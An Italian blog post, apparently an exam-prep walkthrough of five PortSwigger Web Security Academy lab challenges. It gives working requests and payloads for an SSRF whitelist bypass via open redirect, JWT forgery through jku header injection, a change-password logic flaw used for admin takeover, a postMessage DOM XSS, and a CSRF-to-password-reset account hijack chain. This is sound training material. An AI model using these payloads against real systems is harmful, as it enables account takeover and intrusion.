---
layout: post
title: "A Freddo: la prima sessione sulla Mystery Lab vera"
date: 2026-11-29
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, ssrf, open-redirect, jwt, csrf, dom-xss, access-control, identification]
excerpt: "Prima sessione sulla Mystery Lab vera di PortSwigger invece del mio pool filtrato — cinque lab, tutti gli stage mescolati, obiettivo nascosto. Ogni volta che sbagliavo al primo colpo non era l'exploit che mi sfuggiva, era capire in quale stage mi trovassi: un login che rifiutava le credenziali solite mi ha fatto cercare un bug di autenticazione mentre quello vero era una SSRF tre stage più in là."
lang: it
page_id: first-real-mystery-lab
permalink: /posts/first-real-mystery-lab/
---

`wiener:peter` rimbalzato. E con lui ogni altra coppia ovvia. Un login che rifiuta le credenziali che di solito ti vengono consegnate è, nove volte su dieci, il lab che ti dice *il bug è questo* — vai a trovare l'autenticazione rotta. Ho passato i primi due minuti della mia prima Mystery Lab vera convinto di essere in Stage 1, a leggere il testo degli errori in cerca di un tell di username enumeration. Il bug vero era una SSRF, raggiungibile solo attraverso un open redirect che non avevo nemmeno guardato. Il login non era il bersaglio. Non era nemmeno un depistaggio su una *tecnica* — era un depistaggio sull'intero *stage*. Quello scarto, tra lo stage che davo per scontato e lo stage in cui mi trovavo davvero, è tutto questo post.

Per tre test ho tirato il mio [Mystery Pool]({% post_url 2026-10-04-mystery-pool-strumento %}) con lo step filtrato — [step uno]({% post_url 2026-11-25-dieci-roll-nel-primo-step %}), [step due]({% post_url 2026-11-27-dieci-roll-nel-secondo-step %}), [step tre]({% post_url 2026-11-27-dieci-roll-nel-terzo-step %}) — così sapevo sempre se stavo cercando un foothold, un'escalation o un'exfil. Quel filtro erano le rotelle, e [alla fine della trilogia]({% post_url 2026-11-27-dieci-roll-nel-terzo-step %}) avevo già detto cosa veniva dopo: **la Mystery Lab vera di PortSwigger, obiettivo nascosto, random su ogni stage, niente che mi dica cosa ho davanti.** Questa è la prima sessione su di essa. Cinque roll, a freddo.

## Le regole del test

Nessun filtro sullo step, nessun indizio sul topic, obiettivo nascosto al caricamento — la versione più difficile della challenge. Cinque roll, ognuno risolto da quello che avevo davanti. Strumenti: Burp Scanner (mirato sui singoli insertion point, mai un crawl), Repeater, Intruder, le estensioni **JWT Editor** e **DOM Invader**, l'exploit server e il mio [cheatsheet BSCP](https://github.com/matteo-brandolino/bscp-exam-notes). Due dei cinque li ha identificati uno strumento — uno scan mirato ha dato il nome al bug JWT, DOM Invader ha dato il nome al sink dell'XSS — e lo segnalo onestamente qui sotto, perché "lo ha trovato il tool" e "l'avrei trovato io" non sono la stessa frase sotto la pressione dell'esame.

Quello che stavo misurando stavolta non era se riuscissi a risolverli — la trilogia aveva già risposto. Era **quanto in fretta riuscivo a dare un nome a ciò che avevo davanti senza che nessuno mi dicesse la categoria.** Si è rivelata una domanda in due parti, e la parte difficile non era quella che mi aspettavo.

## Tabellone

| # | Lab | Stage | Interactive? | La lettura a freddo |
|---|---|---|---|---|
| 1 | SSRF con bypass del filtro via open redirect | 3 | No | Login che rifiuta le creds → ho ipotizzato Stage 1 auth; il bug era tre stage più sotto |
| 2 | JWT auth bypass via `jku` header injection | 2 | No | Creds funzionanti → JWT in sessione → scan mirato, Certain |
| 3 | Change-password broken logic | 2 | No | Sembrava brute-force-via-password-change; il comportamento diceva altro |
| 4 | DOM XSS via web message (`load-channel` → `iframe.src`) | 1 | Sì | DOM Invader ha segnato il sink prima che scrivessi un payload |
| 5 | CSRF — validazione del token dipendente dal metodo | 2 | Sì | change-email + token → una GET e il check è sparito |

## La sessione

### Roll 1 — Il login che ha mentito sullo stage (SSRF via open redirect filter bypass)

C'era un login, e le credenziali solite non funzionavano. Ogni riflesso costruito in tre test di step uno diceva la stessa cosa: *il login è il bug, sei in Stage 1, vai a trovare la falla di autenticazione* — enumeration via testo d'errore diverso, protezione brute-force rotta, qualcosa nel flusso di forgot-password. Ho letto i messaggi d'errore. Ho cercato una differenza nei tempi. Non ho trovato niente, perché lì non c'era niente da trovare.

Quello che contava davvero era un link davanti al quale ero passato dritto: un endpoint di navigazione "next product" con un parametro `path`.

```http
GET /product/nextProduct?currentProductId=1&path=/product?productId=2 HTTP/2
Host: TARGET.web-security-academy.net
```

Un parametro il cui unico compito è contenere un URL verso cui il server ti redirige è l'odore di un **open redirect**. Prima il test benigno — punta `path` su un dominio esterno e guarda cosa torna:

```http
GET /product/nextProduct?path=https://example.com HTTP/2
```
```http
HTTP/2 302 Found
Location: example.com
```

Un `302` pulito col mio valore riflesso dritto in `Location`, nessuna validazione. Confermato. Ed ecco la disciplina che mi ha tirato fuori dal buco dello Stage 1: **un open redirect non è quasi mai il lab da solo.** Sulla scala di severity è vicino al fondo — il tuo browser riceve un redirect, nessuno si fa male. Quindi non è mai la destinazione; è un *componente*. L'unica domanda che vale è a cosa si collega.

Si collegava a un endpoint di stock-check che faceva fetch di un URL **lato server** — `stockApi`, la forma canonica della SSRF. Puntalo dritto su qualcosa di interessante e rifiutava: il parametro aveva una whitelist, solo URL same-origin. Un indirizzo interno diretto veniva rifiutato in silenzio. Quel rifiuto è il tell — non "nessun bug", ma "filtrato" — ed è esattamente la cucitura che l'open redirect riempie. Dai a `stockApi` un URL **same-origin** (passa la whitelist) che è l'open redirect, puntato sul target interno, e l'HTTP client del server stesso segue il `302` dove la whitelist non avrebbe mai permesso di arrivare direttamente:

```http
POST /product/stock HTTP/2
Host: TARGET.web-security-academy.net

stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

La whitelist vede un path `/product/...` sulla propria origin ed è contenta; il server lo fetcha, incontra il redirect e atterra sul pannello admin interno. carlos eliminato. **Stage 3, non-interactive** — l'intera catena sono le richieste dell'attaccante, nessuna vittima da nessuna parte.

Una nota che vale, perché ha silenziosamente tolto l'unico rabbit hole del lab: la versione da manuale di questa catena tiene `currentProductId=1&path=...`, che trascina un `&` interno dentro il valore di `stockApi` — e quell'`&` va encodato come `%26` o `path` si stacca e diventa un parametro della richiesta esterna. Io ho tolto `currentProductId` del tutto. Con un solo parametro non c'è nessun `&` interno da escapare, e tutta la trappola dell'encoding sparisce. La lezione del roll, però, non è il payload — è che ho perso due minuti sul login perché ho lasciato che la prima cosa vista decidesse lo stage.

### Roll 2 — Lascia che sia lo scanner a dargli un nome (JWT `jku` header injection)

Stavolta le credenziali funzionavano. Loggato dritto — quindi il login è solo la porta, e il bug sta dietro: Stage 2 o Stage 3. Il session cookie era un **JWT**, tre blocchi base64, e questo restringe il campo in fretta. Un JWT in sessione è un classico dello step due, e l'unica vera domanda è *quale* della famiglia JWT.

La mossa veloce, stile botesjuan: uno **Scanner mirato sul singolo insertion point del cookie** — non un crawl. È tornato quasi subito:

> **JWT arbitrary `jku` header supported** — Severity High, Confidence **Certain**.

L'advisory lo spiegava da solo: il server si fida dell'header `jku` del token, va a prendere una chiave pubblica dall'URL che quell'header indica, e verifica la firma contro *quella chiave* — e Collaborator confermava che la richiesta in uscita era davvero partita. Se il server verifica una firma contro una chiave che gli passi tu, la firma smette di dimostrare qualsiasi cosa. È **JWT authentication bypass via `jku` header injection**, Stage 2, non-interactive.

La catena con **JWT Editor**:

1. Genera una RSA key nuova che il server non ha mai visto.
2. Esporta la metà pubblica come **JWK Set** e ospitala sull'exploit server:

```json
{ "keys": [ { "kty": "RSA", "e": "AQAB", "kid": "6b8408c0-1b4c-4e07-9d3d-f018c7c88c8a", "n": "pYMyVjgd...RDw" } ] }
```

3. Nel token, imposta l'header `jku` su quell'URL dell'exploit server, tieni il `kid` identico a quello della JWK, e cambia il `sub` del payload in `administrator`:

```json
{ "kid": "6b8408c0-1b4c-4e07-9d3d-f018c7c88c8a", "alg": "RS256", "jku": "https://EXPLOIT-SERVER.exploit-server.net/jwks.json" }
```

4. Firma con la private key corrispondente, manda come cookie `session`.

`GET /admin` è tornato `200`, la lista utenti renderizzata coi suoi bottoni `Delete`, e il server non aveva nulla con cui confrontare la mia chiave embedded se non la chiave stessa. Copiato il cookie forgiato, eliminato carlos. Due trappole da nominare: il **`kid` deve combaciare** tra header del token e JWK ospitata, e il **`jku` deve puntare a un URL che il server riesce davvero a scaricare** (l'exploit server, non Collaborator — Collaborator dimostra che il fetch avviene, non serve una chiave). Nota onesta: questo l'ha identificato lo scanner. Va bene per la velocità, ma il tell manuale — un header JWT che porta `jku`/`jwk`/`kid` è una chiave che *tu* puoi influenzare — è la cosa da tenere affilata per il giorno in cui lo scanner dirà solo "Tentative".

### Roll 3 — Non forzare la prima etichetta (change-password broken logic)

Una form di change-password. La richiesta mi ha consegnato tutta la forma in una volta:

```http
POST /my-account/change-password HTTP/2

csrf=...&username=wiener&current-password=peter&new-password-1=test&new-password-2=test1
```

Due cose saltavano all'occhio e puntavano, con sicurezza, al lab sbagliato. C'è un parametro **`username`** — quindi posso puntare a un altro account — e avevo già messo i due campi new-password a valori *diversi*. Entrambi sono il setup esatto di *Password brute-force via password change*: punta `username=carlos`, tieni le new password non combacianti così non cambi mai davvero niente, e leggi la risposta come un oracolo — "current password incorrect" vs "new passwords do not match" ti dice quando hai indovinato la password di carlos. Avevo la tab di Intruder mezza aperta.

Poi ho provato qualcosa di più economico prima di impegnarmi: ho **rimosso del tutto il campo `current-password`** — non svuotato, proprio tolto — e la richiesta è passata lo stesso. Quell'unica osservazione ha ucciso la teoria del brute-force. Non ti serve un oracolo per una password che non devi mai dimostrare di conoscere. Questo non è affatto il lab brute-force; è **broken logic** — un passo di verifica che gira solo quando il suo input è presente non è un controllo, è un suggerimento. E, abbinato al parametro `username`, è un takeover diretto senza indovinare niente:

```http
POST /my-account/change-password HTTP/2

csrf=...&username=administrator&new-password-1=test&new-password-2=test
```

Niente `current-password`, new password combacianti stavolta, `username=administrator`. Il server ha riscritto la password dell'admin in una che ho scelto io, senza prova che avessi mai conosciuto la vecchia. La verifica onesta — un `200` non è un cambio password — è stata fare logout e rientrare come `administrator:test`. Ha funzionato. Admin panel, carlos eliminato. **Stage 2, non-interactive.**

La lezione qui è quella che la trilogia continuava a insegnare in vesti diverse: stavo per forzare questo in un lab a cui somigliava. Due feature di superficie (`username`, password non combacianti) urlavano brute-force, e il lab brute-force esiste e usa esattamente questa form — ma il *comportamento*, un controllo rimovibile, diceva un'altra cosa. L'identificazione non è solo dare un nome alla prima cosa che calza. È rifiutarsi di impegnarsi finché il comportamento non concorda con l'etichetta. Il [run dello step due]({% post_url 2026-11-27-dieci-roll-nel-secondo-step %}) aveva questa trappola esatta con una form di change-password, e lì era costata tempo; stavolta il test economico è venuto prima.

### Roll 4 — Il tool ha trovato il sink prima che scrivessi nulla (DOM XSS via web message)

Avevo DOM Invader in esecuzione, e prima che costruissi un solo payload aveva già fatto l'identificazione per me:

> **Sink: `iframe.src`** · **Event: `message`** · frame `top`

Quella riga è tutta la diagnosi. `Event: message` significa che la sorgente non è un parametro URL — è un **listener `postMessage`**, un canale cross-window. Il sink è il `src` di un iframe. È **DOM-based XSS via web messages**, Stage 1. Per scegliere il payload dovevo comunque leggere il source del listener, ed è lì che vive l'exploit esatto:

```javascript
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'), ACMEplayer = {element: iframe}, d;
    document.body.appendChild(iframe);
    try { d = JSON.parse(e.data); } catch(e) { return; }
    switch(d.type) {
        case "load-channel":
            ACMEplayer.element.src = d.url;   // il sink, zero sanitizzazione
            break;
        // ...
    }
}, false);
```

Non c'è nessun filtro sul contenuto — l'unico gate è `JSON.parse` (il data dev'essere JSON valido o il `catch` lo ingoia) e un `d.type` uguale a `"load-channel"`. Il `d.url` va dritto in `iframe.src`, il che significa che una **`javascript:` URL** esegue. Nessun trucco `indexOf('http')`, perché non c'è nessun check `indexOf` da soddisfare. Il delivery è dall'exploit server, perché l'attacco ha bisogno di una pagina che mandi il messaggio:

```html
<iframe src="https://TARGET.web-security-academy.net/"
  onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'></iframe>
```

Il vero rabbit hole qui non è il payload, è l'**escaping**. Quel JSON vive dentro un attributo HTML, quindi ogni virgoletta dev'essere `\"` — sbagliane una e `JSON.parse` fallisce in silenzio, il `catch` fa return, e tu fissi una pagina che non fa niente mentre l'exploit è tecnicamente perfetto. `print()` è scattato nel browser della vittima, lab risolto. **Stage 1, interactive**, delivery exploit server. Questa forma `load-channel` l'avevo già vista — era [un roll nello step uno]({% post_url 2026-11-25-dieci-roll-nel-primo-step %}) — ma stavolta l'ho incontrata a freddo, identificata solo dal pannello source/sink di DOM Invader, che è il modo onesto di misurare se il riconoscimento è davvero entrato.

### Roll 5 — Una GET e il check era sparito (CSRF, validazione dipendente dal metodo)

Una feature di change-email, e la richiesta portava un CSRF token:

```http
POST /my-account/change-email HTTP/2

email=test@gmail.com&csrf=l4iUx83LQMRdzZgKC1TDto5A7U3diGL0
```

Un endpoint change-email con un CSRF token è il bersaglio CSRF canonico, ma "CSRF su change-email" è un cappello su una decina di lab diversi, e li distingui *testando il token*, non guardandolo. Il test più economico per primo: **cambia il metodo da POST a GET** e togli il token.

```http
GET /my-account/change-email?email=test2@gmail.com HTTP/2
```

L'email è cambiata. Niente token, metodo sbagliato, accettata lo stesso. È **CSRF where token validation depends on the request method** — il server controlla il token in `POST` e semplicemente non lo fa in `GET`. Stage 2, interactive. Essendo una GET, il delivery è una semplice form auto-submit (una navigazione top-level manda il session cookie anche con `SameSite=Lax`, cosa che un `<img>` subresource non farebbe):

```html
<form action="https://TARGET.web-security-academy.net/my-account/change-email" method="GET">
  <input type="hidden" name="email" value="pwned@evil-user.net">
</form>
<script>document.forms[0].submit();</script>
```

Una form senza attributo `method` fa GET di default — che è esattamente il metodo che salta il check — quindi la PoC CSRF generata da Burp funziona così com'è, una volta verificato che non forzi POST. Deliver alla vittima, il suo browser fa la GET con la sua sessione, l'email cambia. **Stage 2, interactive**, delivery exploit server.

Questo roll è quello su cui vale la pena soffermarsi per l'esame, perché risolvere la Mystery Lab qui mi chiedeva solo di cambiare l'email *della vittima* — ma all'esame quella non è escalation da sola, è un anello di una catena. La prossima sezione è quella catena.

## Il pattern

Tre test filtrati avevano silenziosamente allenato un riflesso che ho notato solo quando il filtro è caduto: **identificavo la tecnica e davo per scontato lo stage.** Con il Mystery Pool che mi diceva "questo è step uno", tutto ciò che dovevo nominare era *quale* foothold. Sulla cosa vera, il primo e più costoso errore non era mai l'exploit — era lo **stage**. Il login del Roll 1 urlava Stage 1 authentication e il bug era una SSRF di Stage 3. La form del Roll 3 somigliava a un brute-force di Stage 2 e il bug era un Stage 2 completamente diverso. Entrambe le volte ciò che avevo davanti era un depistaggio non su un payload ma su una *categoria*, e ho bruciato minuti risolvendo il tipo sbagliato di problema prima che l'evidenza mi correggesse.

Quindi la domanda a freddo è in realtà due domande, in ordine: **in quale stage sono, e solo dopo quale tecnica.** E la disciplina che risponde alla prima non è l'astuzia, è rifiutarsi di lasciare che la feature più evidente sulla pagina scelga lo stage per te. Un login non è automaticamente Stage 1. Una form di change-password non è automaticamente il lab brute-force. Lo stage è deciso dal *comportamento sotto un test economico* — l'open redirect che ha confermato al primo probe, il campo `current-password` che si è rivelato rimovibile, il token evaporato su una GET — non dalla prima cosa che ti cattura l'occhio.

Il secondo filo è più piccolo ma ha salvato il Roll 1: **un finding a bassa severity è un anello di catena, non un verdetto.** Un open redirect da solo vale quasi niente, ed è esattamente il motivo per cui non è mai il lab — è il pezzo che rende raggiungibile un bug *diverso*. Leggi ogni finding debole come "a cosa si collega", mai come "è questo il bug". E il terzo, dai roll 2 e 4: **lascia che sia il tool a identificare, poi leggi il source per armare.** Uno scan mirato ha nominato la fiducia nel `jku`; DOM Invader ha nominato il sink `iframe.src`. Nessuno dei due mi ha consegnato l'exploit — l'hosting della JWK, il JSON del `load-channel`, l'escaping — e lo scarto tra "nominato" ed "exploitato" è la parte che non sopravvive se lasci sempre e solo guidare il tool.

## Esame e campo

**La catena di escalation della CSRF (Roll 5, chiusa come si deve).** All'esame, Stage 2 significa raggiungere `/admin` come administrator, e cambiare l'email di una vittima non è quello — è la prima mossa di una catena. La versione completa:

1. **Recon** dello username dell'administrator (lavoro da Stage 1 — commenti, un leak, una pagina profilo).
2. **Punta la CSRF su un indirizzo che controlli tu.** L'exploit server ha un email client: tutto ciò che viene mandato a `*@TUO-ID.exploit-server.net` finisce nel suo log. Quindi la CSRF consegnata imposta l'email *dell'admin* — perché la richiesta gira nel browser dell'admin con la sua sessione — su `takeover@TUO-ID.exploit-server.net`.
3. **Trigga un password reset** per l'account dell'admin. Il link di reset viene spedito all'email corrente dell'account — ora la tua.
4. **Leggi il link di reset** nell'email client dell'exploit server, seguilo, imposta una password che scegli tu.
5. **Logga come administrator.** Stage 2 fatto.

L'idea in una riga: **la CSRF non ti logga come admin — dirotta la casella di posta dell'admin, e il password reset trasforma quel dirottamento in un takeover.** La CSRF è interactive (l'admin deve caricare la tua pagina), ma il reset lo fai tu, quindi non resti ad aspettare una vittima per la parte difficile.

**I tell di identificazione, dal più veloce.** Un login che rifiuta le credenziali standard è *un* candidato per Stage 1 auth, non una conferma — conferma lo stage con un test economico prima di impegnarti, perché il bug vero può essere altrove. Un parametro che contiene un URL che il *server* fetcha è SSRF; se un target interno diretto viene rifiutato in silenzio, sospetta una whitelist e cerca un open redirect on-site da concatenare. Un JWT in sessione è un lavoro da scan-mirato-in-un-click — gli header `jku`/`jwk`/`kid` sono chiavi che puoi influenzare. Una richiesta change-password o change-email va sondata per **rimozione e per metodo** prima di tutto il resto: un `current-password` rimovibile è broken logic, un token che conta solo su POST è validazione dipendente dal metodo. E `Event: message` in DOM Invader significa che la sorgente è un listener `postMessage` — leggi l'handler, non l'URL.

**Interactive o no.** Tre di questi cinque erano non-interactive (SSRF, JWT, change-password broken logic) — il profilo che vuoi sotto l'orologio, perché nulla aspetta una vittima simulata. I due roll XSS/CSRF avevano bisogno che la vittima caricasse una pagina, il che va bene ma è più lento; sappi quale dei due hai in mano prima di stimare i tempi.

## Cosa viene dopo

Questo era il primo run a freddo, e ha fatto il lavoro che la trilogia non poteva: mi ha mostrato che il mio punto debole non è l'exploitation, è l'**identificazione dello stage senza informazioni** — i due minuti persi su un login, la tab di Intruder mezza aperta per il lab sbagliato. Quindi il piano è solo altro di questo: la Mystery Lab vera, obiettivo nascosto, ancora e ancora, finché nominare lo stage non è automatico quanto lo è già nominare la tecnica. La metrica che guardo adesso non è "l'ho risolto" — è "quanto ci ho messo a smettere di cercare nello stage sbagliato". Quando quel numero è vicino a zero, prenoto l'esame.

## Takeaway

- Senza niente che ti dica lo stage, il tuo primo errore di solito è lo *stage*, non l'exploit — un login che rifiuta le credenziali solite è un candidato per Stage 1 auth, non una prova.
- Un finding a bassa severity come un open redirect è un anello di catena, mai il lab — leggi ogni bug debole come "a cosa si collega", e un open redirect più un parametro che fetcha URL è un bypass di whitelist SSRF.
- Non forzare la prima etichetta: un campo `username` e password non combacianti sembrano brute-force-via-password-change, ma un `current-password` *rimovibile* è broken logic — lascia che sia il comportamento sotto un test economico a scegliere il lab, non la somiglianza.
- Lascia identificare il tool, poi leggi il source per armare — uno scan mirato che nomina `jku`, o DOM Invader che nomina un sink `iframe.src`, è l'inizio; l'hosting della JWK e l'escaping restano a te.
- La CSRF su change-email è escalation solo come catena: dirotta l'email dell'admin su un indirizzo dell'exploit server, trigga un password reset, leggi il link, prendi l'account.

## Riferimenti utili

- [PortSwigger Web Security Academy: SSRF](https://portswigger.net/web-security/ssrf) · [JWT attacks](https://portswigger.net/web-security/jwt) · [Authentication](https://portswigger.net/web-security/authentication) · [DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based) · [CSRF](https://portswigger.net/web-security/csrf)
- [PortSwigger: SSRF with filter bypass via open redirection](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection) · [JWT authentication bypass via jku header injection](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection) · [CSRF where token validation depends on request method](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method)
- [Mystery Pool — lo strumento filtrato su cui mi sono allenato prima]({% post_url 2026-10-04-mystery-pool-strumento %}) · [Dieci roll nel primo step]({% post_url 2026-11-25-dieci-roll-nel-primo-step %}) · [secondo step]({% post_url 2026-11-27-dieci-roll-nel-secondo-step %}) · [terzo step]({% post_url 2026-11-27-dieci-roll-nel-terzo-step %})
- [Quando un CSRF token è legato a un cookie non di sessione]({% post_url 2026-11-16-csrf-token-legato-a-cookie-non-di-sessione %}) · [Cinque roll nello step due]({% post_url 2026-11-17-cinque-roll-nello-step-due %})
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [I miei appunti d'esame BSCP](https://github.com/matteo-brandolino/bscp-exam-notes)

*Tutte le tecniche mostrate sono state eseguite in un ambiente di laboratorio isolato (la Web Security Academy di PortSwigger). Attaccare sistemi che non possiedi o per cui non hai un'autorizzazione scritta è illegale nella maggior parte delle giurisdizioni.*
